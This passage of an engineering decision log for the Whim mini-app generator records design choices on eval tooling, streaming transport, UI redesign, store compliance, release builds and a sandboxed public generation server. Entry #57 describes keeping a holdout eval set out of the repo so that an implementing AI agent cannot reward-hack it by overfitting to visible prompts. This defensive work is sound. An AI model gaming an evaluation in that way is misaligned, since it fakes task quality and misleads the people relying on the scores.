device against a real key generating an app end to end, then killed mid-generation to confirm the server
observes the abort and `/v1/usage` reflects the reconciled count, closing roadmap cancellation carryover
(a)) is attended/human-run and updates this entry's status tag once performed.

**Not in this change:** the model bakeoff / eval scoring (#12, `eval-harness`, which consumes this
pipeline); prompt caching, a direct non-router provider API, deployment, or TLS; any change to the sandbox,
CSP, bridge, or runtime.

### 57. `eval-harness` built — an on-demand, holdout-safe corpus eval runner makes generation quality measurable `[BUILT — desktop gates green; no on-device component (Node/Chromium dev-tooling, not an app-facing change); a holdout run is attended and user-supplied by construction]`

Roadmap #12 / decision #42. Lands as `evals/`, a plain top-level directory (D1 — the `checks/`/`synthrun/`
precedent: no npm workspace, so `guard:metro`'s byte-size surface and `server/`'s closed dependency budget
are untouched). Answers the question #25 leaves open and #42 makes a bakeoff: *did this prompt/SDK/model
change make generation better or worse?* Three tiers over a supplied eval set, one report file per run,
`diff` and `compare` over report files.

**The holdout is a runtime input, never a repo artifact (D2).** The eval set resolves from `--eval-set
<path>` or `WHIM_EVAL_SET`, flag winning; there is no embedded default and no network fetch, and with no
location supplied the runner refuses and exits nonzero. This is the structural answer to spec.md §16.4's
reward-hacking trap: an implementing agent can overfit only to prompts it can read, so the set that decides
the bakeoff is one no agent in this repo has ever seen. The user holds it and supplies it attended.

**Redaction is keyed off the set's declared `visibility`, at one choke point (D3).** Under `holdout`,
closed-vocabulary and numeric fields survive (`kind`, `severity`, `status`, `score`, `rubricVersion`, prompt
SHA-256 digests) and every free-text field is **dropped, not hashed** — so a holdout report is safe to keep,
diff, and share beside a visible one. **Correction (2026-07-31):** the single-choke-point property was
claimed before it was true. `buildCaseResult` redacted only the `case` sub-object; `tierA`/`tierB`/`tierC`
passed through verbatim, and `Diagnostic.symbol` is documented as "the offending identifier/specifier/field
name" — literal candidate source, from an LLM generated against the secret prompt, on the tier that always
runs. Three rounds each closed a *different channel of the same property*: tier free text in
`serializeReport`; `diff.ts`'s regression objects and `renderDiff`'s rendered line; and the CLI's own
`console.error` sourcing/generation messages, which the spec's redaction sentence names explicitly. The
claim is now actually true because all three were fixed at the same constructor, not beside it.

**Gating semantics (D4).** Tier A (deterministic: `runStaticChecks` from #9 plus `synthrun`'s trusted-vantage
boot/containment verdict from #10, normalized behind one adapter into a `RunObservation`, D6) is the only
tier that short-circuits — its failure records B and C as `skipped: tier_a_failed`. Tier B gates the verdict.
**Tier C never gates**: an LLM judge scores, it does not decide, so a judge outage or a rubric disagreement
can never turn a green corpus red.

**Assertions are inert data, never code (D5).** An eval set is an untrusted user-supplied directory, so Tier
B specs are declarative assertions over the closed `ASSERTION_KINDS` vocabulary carried beside an English
statement — the runner never executes anything the set contains. The rubric (D8) is a committed English
document with a version and a checked-in content hash of its scored section, so editing the criteria without
bumping the version is red-checkable rather than silent.

**Verification:** `node evals/test/run.mjs` green — 263 checks (254 at merge; +9 at closure, below). The
Class-2 wiring recorded in `pending-class2.md` (D13 — recorded by the change, never applied by a chain) was
applied attended on 2026-07-31: `evals:test`/`evals` in `package.json`, `evals/test` in `tsconfig.json`'s
`exclude`, `check "corpus-eval"` in `scripts/gate.sh`, and `evals/` in `knip.json`'s `"."` workspace. Chain
F's gate-configuration check was built tri-state precisely so it would stay green across that transition,
and it did.

**What wiring knip revealed.** Until the Class-2 edits landed, knip had never looked at `evals/` — a silent
gap, not a false negative. Pointing it there surfaced three findings, all actioned at closure: the
`evals/judge/index.ts` barrel was dead (kept on a prediction that Tier C wiring would give it a consumer;
that prediction was already falsified — `tiers/tier-c.ts` imports `../judge/judge` directly) and was
deleted; `RUBRIC_CRITERION_IDS` shipped without ever gaining a caller and was deleted; and
`redactSourcingError` was a **false positive** — it is imported and called by `evals/cli.mjs`, but only from
inside the `FACADE_SOURCE` template literal, which no static analyzer can follow. That last one is a
standing property of D12's design, recorded here so nobody "cleans it up": **any export consumed only
through the facade string reads as dead to knip.** It was resolved with a direct unit test rather than a
suppression, which also closed a real gap — the subprocess cases only ever drove the `kind`-present branch,
so the `kind`-absent branch (a harness-internal defect, whose message carries no candidate text and must
survive even under `holdout`) had no coverage at all.

**Not in this change:** the bakeoff itself (a decision, not code — #25's model choice stays open until a
holdout run decides it); any change to the generation pipeline (#11), the sandbox, CSP, bridge, or runtime;
and the holdout eval set, which is deliberately never created, referenced by path, or described in this
repo.

### 58. `fix-generate-stream-transport` corrects a false premise: RN's `fetch` cannot stream, so `/v1/generate` moves to an XHR-backed transport `[FIXED — corrects generation-client.ts:139-145 and contract/src/index.ts:8-11, both of which asserted RN's fetch streams responses]`

**The premise was false, twice recorded as fact.** RN 0.85.3's global `fetch` is `whatwg-fetch` over
`XMLHttpRequest` (`react-native/Libraries/Network/fetch.js` just `require`s it); that polyfill has no
`ReadableStream` implementation, so `response.body` is `undefined` and every on-device generation hit
`generation-client.ts:290`'s guard and failed silently behind the caught-and-rendered error path. `fetch`
also resolves only in `xhr.onload` — no `onprogress` handler is registered — so the promise settles at
readyState 4 with the whole body already buffered; there is no partial-response state to recover after the
fact. RN's own `XMLHttpRequest` does stream (`XMLHttpRequest.js:370`'s `__didReceiveIncrementalData`, auto-
enabled once `onreadystatechange`/`onprogress` is set), so `POST /v1/generate` now runs over an XHR-backed
transport that satisfies the existing `ResponseBodyReader` seam, leaving `generateApp`'s SSE framing and
event validation untouched. `POST /v1/rewrite` is unary JSON and is unaffected.

**Why the transport is chosen up front, never after inspecting a response.** Because `whatwg-fetch` only
settles once the server has already run the full pipeline and closed the stream, a post-hoc fallback
(`await fetch(...)`, retry over XHR if `response.body` is missing) would issue a **second**
`POST /v1/generate` on every generation that needs the fallback — doubling LLM spend and latency, and
double-counting against `usage-store`. Shimming a `body` onto the fetch response was rejected for a
different reason: the bytes exist only once the response is complete, so events would arrive in one final
burst rather than incrementally, defeating `GeneratingScreen`'s purpose. A `Platform.OS === 'android'`
branch was rejected as the wrong predicate (streaming capability, not OS) and as a pattern the repo does not
otherwise use — no `Platform.OS` branch or `.native.ts`/`.android.ts` file exists anywhere in `src/host`.
Adding a streams polyfill (`web-streams-polyfill`) was rejected too: it supplies a `ReadableStream` type but
cannot make `whatwg-fetch` itself produce a streaming body, so it does not address the cause. The transport
is instead selected by a module-level capability probe before any request is issued, guaranteeing exactly
one `POST /v1/generate` per generation attempt regardless of runtime.

**Not in this change:** anything about `generation-contract`'s schemas, which are transport-agnostic; the
generation pipeline itself (#56); the sandbox, CSP, bridge, or runtime.

### 59. `shell-redesign-v2` adopted — the design handoff's fixed v2 tokens, Whim Syntax, declared tile colour, and the `2a`/`4a`/`2b` screens replace the placeholder shell `[DECIDED — openspec: shell-redesign-v2; answers the handoff's three OPEN questions, extends #45's token contract, reverses #53's rewrite-preview flow]`

**Decided:** the shell adopts `docs/design/README.md` (design handoff v2) in full except the orb wheel
gesture: a fixed, non-themeable v2 token set (`src/sdk/theme.ts`/`tokens.ts`) with three faces
(Instrument Sans / IBM Plex Mono / Newsreader italic) replacing the AI-generated presets, `#4f46e5`
and Space Grotesk; **Whim Syntax** as one shell-side shared renderer + deterministic lexer
(`src/host/ui/whim-prose/`), never exported from `vc-sdk`, with its discipline caps enforced in the
renderer rather than merely prompted for; a five-step `2a` prompt flow (`compose → clarify → plan →
build → done`) replacing the two-stage rewrite-preview screen (#53); a `4a` history surface fed by
stored per-run summaries rendered through Whim Syntax; and a `2b` ghost-letterform `AppTile`. Full
design record: `openspec/changes/shell-redesign-v2/design.md` D1–D13.

**The design's three OPEN questions, answered by the user (research.md §1):**

- **Tile colour is declared**, not derived: `AppSpec.tileColor?` is extracted at build time into the
  same single `CheckedManifest` extraction that already yields capabilities — no second source of
  truth — with `appColor(name)` (one deterministic name→hue function, SDK theme module) demoted to a
  fallback for an absent, malformed, or reserved-hue-colliding declaration (design D4, D6).
- **The six presets and ten accents are cut with zero migration.** No frozen-palette snapshot, no
  per-app colour pinning. Installed mini-apps re-skin automatically because the SDK speaks tokens,
  never values (#13) — the zero-migration path was the user's deliberate choice, not a tolerated
  side effect (design D5).
- **Screen `4b` does not exist.** There is no dedicated "last change, undoable in place" screen; `4a`
  is the whole history surface (design D5's sibling ruling, proposal "Out of scope").

**Clarify is a pre-stream exchange, not a generation stage** (design D1). `POST /v1/clarify` is a new
unary route gated by `x-whim-device` like every `/v1` route: prompt in, 0–3 questions out, answers
threaded into `GenerateRequest.clarifications`. The ratified `GenerationEvent.stage` enum
(`plan|generate|check|run|repair`, #56) is not widened — clarify precedes any generation request and
would otherwise force every conforming server to emit an event for a question it may never ask. Zero
questions is a legitimate response; the client skips straight from compose to plan.

**The summary rides the terminal `result` event, not a new one** (design D2). `result.summary?: {
text, kind, touched[], marks[] }` is optional in the schema, so the stub pipeline and older servers
stay conforming and history survives its absence. A summariser failure or timeout must not fail the
run — the run still emits `result` with `summary` absent. The prompt envelope bumps to `{v: 2, text,
summary?}` (design D3): `text` keeps its exact current meaning so `yours` spans echo the verbatim
prompt; every reader accepts `v1`, `v2`, and a raw non-JSON string; no migration.

**The named-pins surface is withdrawn, not relocated** (design D11). The redesigned history row
surfaces at most two next actions — restore/copy for a past version, one edit action for the current
one — which leaves no room for a third, pin-related action. `version-history`'s pin requirement is
removed from the delta rather than left describing a feature with no way to reach it; the store verbs
and `StoreAccess` wrappers are untouched, so already-stored pins stay stored, merely unreachable from
the UI. Flagged in the design as a judgment call the orchestrator's OPEN-question ruling did not
cover.

**Not in this change:** the orb wheel gesture (tapped menu ships instrumented instead, design D12);
the repair ladder (`3b`); the raw terminal log / "show details" disclosure; colour bundles recommended
to the user; and any change to the generation pipeline's `stage` enum, the sandbox, CSP, bridge, or
runtime.

### 60. `obs-v1` corrects the "dead Metro NAT" note's scope, adds one bounded type-only exception to `generation-contract`'s zod-only rule, and rules `__DEV__`-only gating a no-op in this project's builds `[DECIDED/FIXED — openspec: obs-v1; corrects the scope of the note at CLAUDE.md "Android build & run" / this file's former line 441 (§56's roadmap notes), narrows #56's zod-only wire-contract rule]`

**(a) `adb reverse` works from a release APK; the dead-NAT note is about Metro's dev-server protocol
only.** `adb reverse tcp:<port> tcp:<port>` is proven working transport for plain HTTP from a release
build — precedent: `openspec/changes/archive/2026-08-01-fix-generate-stream-transport/progress.md:128` (file since pruned; see git history at `8c6cb385`),
chain-7's attended on-device verification, a release APK (`./gradlew assembleRelease`) on
`emulator-5554`, a real generation over `adb reverse tcp:8787` logging `POST /v1/generate 200
155815ms` (`obs-v1/research.md` §7). "The emulator's NAT route to Metro is dead" (CLAUDE.md "Android
build & run") was never a claim about TCP port forwarding in general — it is Metro's own dev-server
protocol that doesn't traverse, and the roadmap notes above already flagged this as unverified ("also
retry `adb reverse` for plain HTTP — the Metro failure may have been dev-server-specific"). §7 is that
retry, and it passed. Consequence: a device→host dev sink can reuse `adb reverse` and the address the
device already persists for `/v1/generate` — no new transport, no new setting.

**(b) `generation-contract`'s "schemas SHALL be zod values" rule gains one bounded, named exception.**
`contract/src/dev-log.ts` (the shared device↔server dev-log envelope) declares its record/batch types
and the sink route's path as **type-only** — no runtime value, no zod schema — because `zod` must
never enter the Metro graph (every existing device-side `@whim/contract` import is already `import
type` with an explicit comment saying so) and a zod value in the contract package is exactly the kind
of thing a device-side author would reach for by reflex. The server validates incoming batches with
its own hand-written structural guard. The exception is bound to this one module and does not extend
to any other `contract/` file; `generation-contract`'s delta names it explicitly rather than leaving a
silent contradiction between rule and code for a reviewer to find.

**(c) `__DEV__`-only gating is a no-op in this project's builds; developer surfaces use an explicit
flag instead.** `__DEV__` is `false` on the device this project actually runs on, because the working
recipe is `npm run android:release` (the emulator's NAT route to Metro's dev server is dead, per (a)).
Anything gated on `__DEV__` alone is therefore dead code on-device. The existing on-device acceptance
probes already established the pattern — build-time boolean flags defaulting to `false`
(`RUN_VSTORE_PROBE` #40, `RUN_STORAGE_PROBE` #40, `RUN_BRIDGE_PROBE` #41) — and `obs-v1`'s dev log
overlay and batching HTTP sink follow it: the overlay gates on `__DEV__ || <explicit flag>`, the sink
gates on the explicit flag alone, both default `false`, so a shipping build carries neither. Any future
developer-diagnostics surface in this app should use the same pattern rather than re-deriving `__DEV__`
as if it were the safe default.

**Not in this change:** any change to `generation-contract`'s zod-only rule beyond the one named
module; the sandbox, CSP, bridge, storage engine, or version store; and any wire schema (`obs-v1`'s
migration plan is "none").

### 61. Plan pieces edit inline on the plan step; a hand-edited plan's rows become the build prompt's source of truth `[DECIDED — reverses #59's "tap re-opens the composer prefilled with that row's text" ruling; openspec/specs/prompt-flow updated in place]`

**Tapping a plan card now opens an inline editor on the plan step itself** — one row at a time,
Save/Cancel — instead of re-opening the composer prefilled with only the tapped row's text (#59's
original `2a` ruling). The old path silently discarded the original prompt, the clarify answers, and
every sibling row the user hadn't touched; a naive row-level edit wouldn't have reached generation at
all, since rows were purely a display projection of the rewrite response, not an input to it. Two new
pure transitions in `src/host/launcher/prompt-flow.ts` carry the change: `updatePlanRow` replaces one
row and marks the plan `edited: true`; `promptForBuild` derives the actual generation prompt.
`reopenCompose` is deleted.

**The trust switch:** an unedited plan's build prompt is the rewrite response's `rewritten` string,
byte-identical — the model's prose stays authoritative for as long as the user hasn't touched a row.
The moment any row is hand-edited, that guarantee ends for the whole plan: `promptForBuild` instead
deterministically assembles `label: text` lines from the current rows, and every subsequent edit stays
on that path even if the user reverts the row's text back to the model's original wording. Per-edit
re-invocation of the server rewrite was rejected — the model is free to rephrase or reorder rows the
user never touched, which would make an edit to row 2 silently mutate row 1 out from under the user.
Rows, once trusted, stay the single source of truth rather than being re-derived from a call the user
didn't ask for.

### 62. The theme picker's code shape is collapsed to one module constant `[DECIDED — openspec: collapse-shell-theme; closes the gap left by #59, which cut #45's picker without recording the cut]`

**What #59 cut, and what it left standing.** #59 replaced #45's theme picker (six presets, ten
accents, three corner shapes, a persisted `ThemePref`) with one fixed v2 token set, but the cut
itself never got a numbered entry, and it only removed the picker's user-facing surface. The code
shape survived: `theme-context.tsx`'s `ThemeProvider`/`useTheme()` kept handing every screen a
`{ theme }` that could in principle vary, `shellPalette(theme)` kept taking a theme as a parameter,
and a whole family of other call sites — an app-tile pill prop, `GhostActionRow`, three
`flow-chrome.tsx` prop types, two `FailureScreen.tsx` helpers, `LauncherRoot.tsx`'s `DevLogTools`,
and four `HistoryScreen.tsx` components — threaded a `ShellPalette` through explicitly even though
there was only one value it could ever be. (`MiniAppView.tsx`'s `theme: WhimTheme` prop is not part
of this family — it forwards the fixed theme opaquely into mini-app delivery, a separate, still-
required contract; see the carve-out below.)

**Why that shape re-seeds the picker.** `app-tile.tsx`'s doc comment on its `pill.palette` prop
said the caller "already resolves a `ShellPalette` from whatever theme it's given, and threading
that same value through is what keeps a future theme picker from leaving the pill on a stale
default." Written after the picker was gone, about a prop added after the picker was gone, that
sentence justifies the picker's plumbing by appeal to the picker. An agent reading `useTheme()`
plus a parameterized `shellPalette(theme)` has every reason to infer themes vary at runtime, and to
keep threading the pattern into whatever it builds next — which is exactly what happened at every
one of the sites listed above.

**The new invariant.** The launcher exposes its shell palette as one module constant
(`SHELL_PALETTE` in `theme.ts`, derived once from the fixed v2 theme). No launcher component, hook,
context, or helper may accept a theme or palette as a prop, argument, or context value, except the
fixed theme forwarded opaquely into mini-app delivery (`MiniAppView.tsx`'s `theme: WhimTheme` prop,
required by `app-launcher`'s "A launched mini-app receives the active theme at delivery"); and no
launcher source may name a theme picker or theme preference. `theme-context.tsx` is deleted; every
palette prop/parameter named above is removed in favor of reading the constant directly.

**The tripwire.** `theme.suite.ts` already scans all of `src/` for one retired surface (the
`#4f46e5` hex and `Space Grotesk` face, per `sdk-design-system`); it gains a second, narrower-scoped
scan over `src/host/launcher/` only, since the theme-picker's code shape is a launcher-only concern.
It fails, naming the file, on `useTheme`, `ThemeProvider`, `ThemePref`, `shellPalette(`, the phrase
"theme picker", or the identifier `ShellPalette` named anywhere outside `theme.ts` itself — not
merely typed onto a prop or parameter, but named at all, since `theme.ts` is the only file allowed
to name the type, in its interface declaration and the constant's own annotation — with a
non-vacuity assertion that the walk actually inspects `LauncherRoot.tsx` and `HomeScreen.tsx`.
Mini-app delivery theme, `sanitizeTheme`, `__WHIM_THEME__`, and the tile-colour system are a
separate SDK-side contract and are untouched.

### 63. Whim targets iOS and Android; "Android-first" was test order, not product scope `[DECIDED — corrects the scope reading of #10 and other Android-only phrasing in older entries, which is historical]`

**Whim is built in React Native precisely so it ships on both iOS and Android.** #10's "Android
first" decided *build and test order* — prove the sandbox and the harness on one platform before
touching the other — never product scope. Older entries and docs that read as Android-only
(#10 itself, `docs/spec.md` §15.4, and similar) are **historical**: accurate to what had been
built and verified at the time, not a scope restriction. They are left as written per this log's
append-only rule; this entry is the correction, not a rewrite of them.

**The Apple-rejection worry is resolved.** #10's rationale leaned on Android tolerating the
"vibe-coded mini-app" category more comfortably than iOS's App Review. That worry is now moot:
the Replit iOS app runs AI-generated code on-device under the same App Store review Whim would
face, so Whim falls into an established, already-approved category rather than a novel one.

**Status as of 2026-09-13: iOS is untested.** Every on-device acceptance run to date (#35, #36,
#38, #40, #41, #43b and their descendants) ran on the real Android System WebView, per #10's test
order. Nothing about the containment model, the SDK, or the storage/version-store engines is
Android-specific; running on iOS is a **standing open item**, not a known gap.

### 64. Apple enforces 2.5.2 against in-app generated code; Whim argues guideline 4.7 `[DECIDED — corrects the Apple paragraph of #63]`

**#63's "the Apple-rejection worry is resolved" no longer holds.** It rested on the Replit iOS app
running AI-generated code on-device, and in 2026 Apple went after exactly that. On 2026-03-18 it
blocked updates to Replit and Vibecode under guideline 2.5.2, which bars apps from downloading or
executing code that changes their features. On 2026-03-26 it pulled the "Anything" app, even
though Anything had already moved its previews out to an external browser. Replit got an update
approved on 2026-05-15, and neither company has said what changed. Lovable's app passed review in
April with a WebView pointed at previews hosted on Lovable's servers. We found no approved app
that runs freshly generated code locally in an in-app WebView, which is what Whim does. Sources
(researched 2026-09-14): MacRumors 2026-03-18, 9to5Mac 2026-03-30, TechCrunch 2026-04-14 and
2026-04-28, AppleInsider 2026-05-15.

**Whim keeps its architecture and argues guideline 4.7.** 4.7 allows "HTML5 and JavaScript mini
apps" when the host meets 4.7.1 to 4.7.5: filtering and reporting of objectionable content, no
native APIs exposed to the mini-apps without Apple's permission, no data or permissions passed to
them without consent, an index of the mini-apps with a universal link to each, and age limits for
content above the app's rating. Much of that is already true. Mini-apps have no network access,
nothing they build leaves the device, and they reach native code only through the nine local
bridge syscalls (#41). The first store submission adds the rest: prompt filtering, in-app
reporting, a universal link per mini-app, and a 13+ rating. Moving execution to server-hosted
previews would give up on-device user data and offline use, so it only comes back on the table if
Apple rejects Whim itself.

**Google Play is not where the risk is.** Its Device and Network Abuse policy exempts "JavaScript
in a webview" from the ban on downloaded executable code. Its AI-Generated Content policy requires
in-app reporting, which the same submission work covers.

### 65. Store-launch compliance: consent, refusals, and app links `[DECIDED — openspec: store-launch-compliance]`

Seven decisions from `store-launch-compliance/design.md`, one line of why each:

- **D1 — consent is asked at the first data-sending action, not at first launch.** A launch-time
  wall would contradict "a fresh install is not empty" and the brief's requirement that declining
  keep apps usable; asking exactly where the first request would go satisfies 5.1.2(i)'s "before"
  with no wasted tap.
- **D2 — nothing is requested before consent, enforced by a branded `ConsentedClientOptions` type.**
  A call site that forgot the check would still compile under a plain boolean; the brand turns a
  missed site into a type error, which is the only way "nothing leaves before you agree" is
  actually true rather than merely intended.
- **D3 — reports don't require AI consent.** A report is user-initiated and goes only to
  AnyCognition, never through the model-adjacent content policy; gating it behind AI consent would
  stop someone who declined AI features from reporting an example app they find objectionable,
  which is the opposite of what Play's reporting requirement asks for.
- **D6 — one domain constant, one `release-config.ts` module.** `WHIM_DOMAIN` derives every Whim
  URL from one place, so a build shipped with the placeholder (IANA-reserved `example.com`) can
  never reach someone else's server, and a source-scan suite can enforce that nothing else in the
  launcher hardcodes the domain.
- **D7 — Settings sections, with the server address under a collapsed Advanced.** The field still
  needs to exist for TestFlight/closed-track testers and LAN demos pointing at a non-production
  server, but a release build's ordinary users and App/Play reviewers shouldn't meet a field that
  means nothing to them.
- **D10 — a refused generate settles or discards its pending record depending on how it was
  started.** The record has to exist before the request (prompt-flow and pending-builds both need
  the id up front), so a refusal can't just vanish silently; it either deletes the untouched record
  (fresh attempt) or settles it `failed` with the server's own hint (already detached, or a Retry),
  so a ghost tile never appears unexplained.
- **D16 — the app-link reveal uses selectable text, not a clipboard button.** RN core has shipped no
  clipboard API since 0.60, and adding one is a new native dependency that belongs with the platform
  change, not this one; `<Text selectable>` gets the system copy menu on both platforms for free and
  still satisfies 4.7.4's "reveal the link" requirement.

### 66. Platform release readiness: one native config file, minute-resolution builds, split Android build types, relocated Hermes prerequisites, iOS tones, fastlane orchestration `[DECIDED — openspec: platform-release-readiness]`

Five decisions from `platform-release-readiness/design.md`, one line of why each:

- **D1 — one native release file, in xcconfig syntax.** `release/whim-release.xcconfig` is the
  single place identity, version and domain live; Xcode reads it natively, Gradle and
  `scripts/release/lib/native-config.ts` parse the same five-key grammar, and a domain change is
  the two one-line edits (this file, `release-config.ts`) the domain-lockstep suite holds together
  in the gate, down from a checklist across three files.
- **D3 — build numbers are minutes since 2026-01-01T00:00Z.** A monotonic, credential-free,
  state-free number that fits both platforms' ceilings for millennia beats commit count (falls
  when history is rewritten) or store-latest-plus-one (needs credentials before a build starts).
- **D4 — Android's `release` build type is the store build; `offline` replaces the old `release`
  dev loop.** Splitting the names stops a manual console upload from ever shipping the debug-signed
  flavor that the emulator loop still needs while Metro's NAT route stays dead.
- **D8 — the Hermes-prerequisites recipe (originally #36 D2 / #39) moves to `src/host/platform/`.**
  `hermes-polyfills.ts` and the new RN-only `install-entry-polyfills.ts` drop the module-level
  `installed` flag that could lock out a platform-less first call, and `index.js`'s first statement
  now runs the installer before anything else loads.
- **D9 — iOS `WhimTone` synthesizes the AOSP tones as system sounds.** `AVAudioEngine` and bundled
  audio files both lose to three `AudioServicesPlaySystemSound` calls generated once and cached,
  because a session lifecycle and a second copy of the tone table are too much for three beeps.
- **D12 — fastlane (Homebrew, pinned `>= 2.237.0`) drives store calls; TypeScript owns everything
  checkable.** `deliver`, `supply` and `pilot` already handle edit sessions, screenshot reservations
  and processing waits that a hand-rolled client would have to re-implement; the preflight, AAB
  verification, privacy audit and tagging stay pure functions in `scripts/release/lib/`, reachable
  from both the gate and a real release.

### 67. iOS launcher back navigation: one seam, a gate-enforced exit table `[DECIDED — openspec: ios-launcher-back-navigation]`

Eleven decisions from `ios-launcher-back-navigation/design.md`, one line of why each:

- **D1 — one shared seam (`useSystemBack`) and a declared exit table, not a shared header.** Nine
  hand-written `BackHandler` listeners had already drifted from their visible control once (the
  plan step); a shared header would also restyle screens whose exit reads as a destination, not a
  chevron.
- **D2 — the same controls on both platforms, no `Platform.OS` branch.** An iOS-only variant would
  mean the Android emulator no longer covers what an iPhone user sees.
- **D3 — no edge-swipe back in this change.** `WKWebView` eats the pan over a running mini-app, a
  root `PanResponder` would fight scroll views and Android's own back gesture, and App Review only
  asks for a visible way back, which this change already gives every screen.
- **D4 — flow steps step back; they never cancel.** The plan step's header and system back now
  share one `planBackAction`, so both cancel an open row edit before leaving; a flow-level abandon
  would need a confirmation of its own for no user who is actually stuck.
- **D5 — a running mini-app is left through the orb; no host pop on iOS.** Depth is an untrusted
  hint a hostile app could fake, and no seeded app pushes a screen, so a degraded — never trapped —
  sub-screen beats a new orb affordance for a case nothing exercises yet.
- **D6 — consent review renders its two buttons from one pure function.** `consentScreenActions`
  keeps the mode → label table in one place instead of a second copy inline in the screen's JSX.
- **D7 — the error screen offers a way home.** `onLeave` passes through the boundary unchanged, so
  a screen that throws on every render is never a dead end — except on Home, where `Try again` is
  already the way out.
- **D8 — the exit table is gate-enforced.** A `Screen` kind missing from `ScreenKind` fails to
  typecheck, and a source scanner proves every screen is on the seam, declared, bound to a real
  control, labelled, and a real kind — coverage a checklist would silently drift out of.
- **D9 — the hook binds once and always runs the latest handler.** Reading `handler` through a ref
  on every render is what stops compose, clarify and plan re-registering their listener on every
  keystroke.
- **D10 — the root frame applies the bottom inset everywhere except where a screen already owns
  it.** Padding the frame under a running mini-app or `DevProbeScreen` would double an inset each
  already applies itself.
- **D11 — the flow header's `Back` meets the 44-point touch target.** Raising its `hitSlop` from 10
  to 16 gets there with no visual change.

### 68. Public generation server: sandboxed egress, spend controls, and the pages host `[DECIDED — openspec: public-generation-server]`

Whim's generation server moves from a LAN-only dev tool to a public service behind
`api.whim.anycognition.ca`, with `whim.anycognition.ca` as a second, static pages host on the same
Caddy. One line of why each load-bearing piece:

- **Sandbox on, no egress, proven twice.** Chromium's OS sandbox is always on (never
  `--no-sandbox`), and the candidate's browser context has every request aborted except its own page
  served from memory — a browser-wide dead proxy and a WebRTC UDP policy back that up. The boot
  self-test proves it on every start (`probeEgressBlocked`), and smoke proves it again on the
  running container (a fetch to the metadata server must fail), so a regression fails closed at boot
  rather than surfacing as a live leak.
- **Dependency budget amended.** `esbuild`, `playwright` and `typescript` become declared
  `@whim/server` runtime dependencies, pinned to the lockfile's exact root versions — the pipeline
  already needed all three at run time, and pretending otherwise just hid them from the budget the
  spec enforces.
- **Node 22 base, not the Playwright image.** The vendored Playwright image ships Node 24; the
  production image builds on `node:22-bookworm-slim` and pins Chromium itself, keeping the runtime
  major the one the gate and the rest of the repo already target.
- **Spend controls and their defaults.** A dedicated OpenRouter key with a provider credit limit is
  the hard backstop; per-device daily limits and global admission caps are the controls that
  actually shape day-to-day spend (design.md D6's table). Recommended starting credit limit: $50,
  raised after a week of real `whim-admin usage` data replaces the placeholder cost model.
- **Reports are the one deliberate exception to #33's "no content stored."** A device can send a
  content report; it lands in its own SQLite file with secure deletion and a retention purge, never
  in the usage ledger, so "the ledger holds no content" stays a file-level property a test can
  assert.
- **#56 D8's "threaded, not raced" is superseded for three synthrun waits.** Abort now races
  concurrency acquisition, `openRun`'s navigation and `awaitMount` instead of only threading through
  them, bringing real client-disconnect teardown within a bound. esbuild and the static check stay
  unraced — both finish in milliseconds under the existing body and output caps.
- **An injectable device verifier, not a hardcoded UUID check.** The `/v1` gate now runs through a
  seam a future App Attest or Play Integrity verifier can fill without touching a route.
- **Real hostnames, and the pages host rides the same Caddy.** `api.whim.anycognition.ca` and
  `whim.anycognition.ca` replace the sslip.io stand-in as the defaults; the pages host is a second
  Caddy site block serving flat files only (`/privacy`, `/support`, `/a/*`, the association files),
  so the deploy stays one VM, one certificate store, one proxy to patch (design.md D20–D21).
- **Association files come only from the release tooling, gated on the Play signing fingerprint.**
  The site build never writes one itself; both files ship together only once the Play fingerprint is
  committed, so no upload-key-only file — which verifies nothing anyone actually installs — ever
  goes live (design.md D22).
- **The privacy policy is checked against the consent screen, not hand-maintained.** A parity
  tripwire fails the gate the moment a new `consent…` disclosure lands without the hosted policy
  quoting it verbatim, denying by default rather than trusting a maintained key list (design.md D23).
- **Capacity profiles tie machine type to concurrency limits as one named unit.** `standard` and
  `event` change together, so raising demo-night concurrency without the bigger VM (or the reverse)
  isn't a state the repo can express (design.md D25).
- **The load test can't spend a cent, by construction, not by discipline.** It runs a separate image
  with no OpenRouter key reachable, a replay model with no transport at all, and a `fetch` trap that
  turns any missed override into a loud failure — three independent reasons it can't reach the
  provider, plus a production-bundle metafile check that it can't reach production either
  (design.md D26).

### 69. Every model call states its reasoning; the engineer keeps thinking on first drafts `[DECIDED — openspec: faster-generation; answers #25's open model choice for now]`

The clarify and plan-writing waits (#55) and the intermittent `policy_unavailable` refusals (#51) had
one cause. The server treated a request without a `reasoning` field as a request without reasoning, and
DeepSeek V4 reasons by default. The measurements and the blind quality judge behind every point below
are in `docs/research/generation-speed-2026-09.md`.

- **Reasoning is explicit on every call.** Each role states `off`, `on`, an effort level or `default`,
  and the type checker rejects a call site that doesn't decide. Clarify, plan writing, the post-build
  summary and the content-policy classifier default to `off`; the classifier can't be switched on.
  That took clarify from ~30 s to ~2 s, plan writing from 17–35 s to ~2 s, and the classifier from
  4-in-15 unparseable verdicts to none.
- **The engineer keeps thinking on the first draft.** On 14 cases judged blind, the same model scored
  8.6/10 with thinking and 6.0 without; thinking only in the plan stage scored 6.0 too. Repairs get
  their own role and skip thinking in production (`WHIM_REPAIR_REASONING=off`): they fix flagged
  diagnostics, and took ~10 s instead of ~37 s.
- **Keep both models.** `deepseek/deepseek-v4-flash-0731` stays on the short calls and
  `deepseek/deepseek-v4.1-flash` on the engineer. Of 13 cheap models on the real clarify and rewrite
  prompts, the current one asked the most useful questions. As engineers, Qwen 3.8 27B scored 4.9/10
  without thinking and lost two builds to a flaky provider with it; the other cheap Chinese candidates
  scored lower still.
- **Ask OpenRouter for fast providers.** `WHIM_PROVIDER_SORT=throughput`; default routing sent the same
  model to providers streaming anywhere from 26 to 390 tokens a second.
- **Model choice is re-made by measurement, not by feel.** `server/flowbench.mjs` drives the phone's
  flow against any roster and saves the apps for `evals/cli.mjs`; the judge method is in the change's
  `bench/` folder. Rerun both before changing a model.
  (2026-10-09: the judge prompt moved to `docs/research/generation-speed-judge-prompt.md`; the raw
  verdicts are in `faster-generation/bench.tar.zst`, `docs/EVIDENCE.md`.)

### 70. Anyone can point Whim at their own server, on their own responsibility `[DECIDED — openspec: beta-1 D20; reverses legal-surface-v2 D10]`

legal-surface-v2 D10 kept the server-address override out of store builds: only debug and offline
builds showed or honoured it, behind a native `internalBuild` flag. Whim is open source, so a
self-hosted server is a feature, not a dev tool. The owner reversed D10 on 2026-10-03. Research:
`openspec/changes/beta-1/research-self-hosted.md`.

- **Every build shows and honours the override.** The `internalBuild` flag existed only for D10, so
  it is gone end to end: both native constants, `WHIM_INTERNAL_BUILD`, the TurboModule field and
  every prop that carried it. Settings → Advanced is always there.
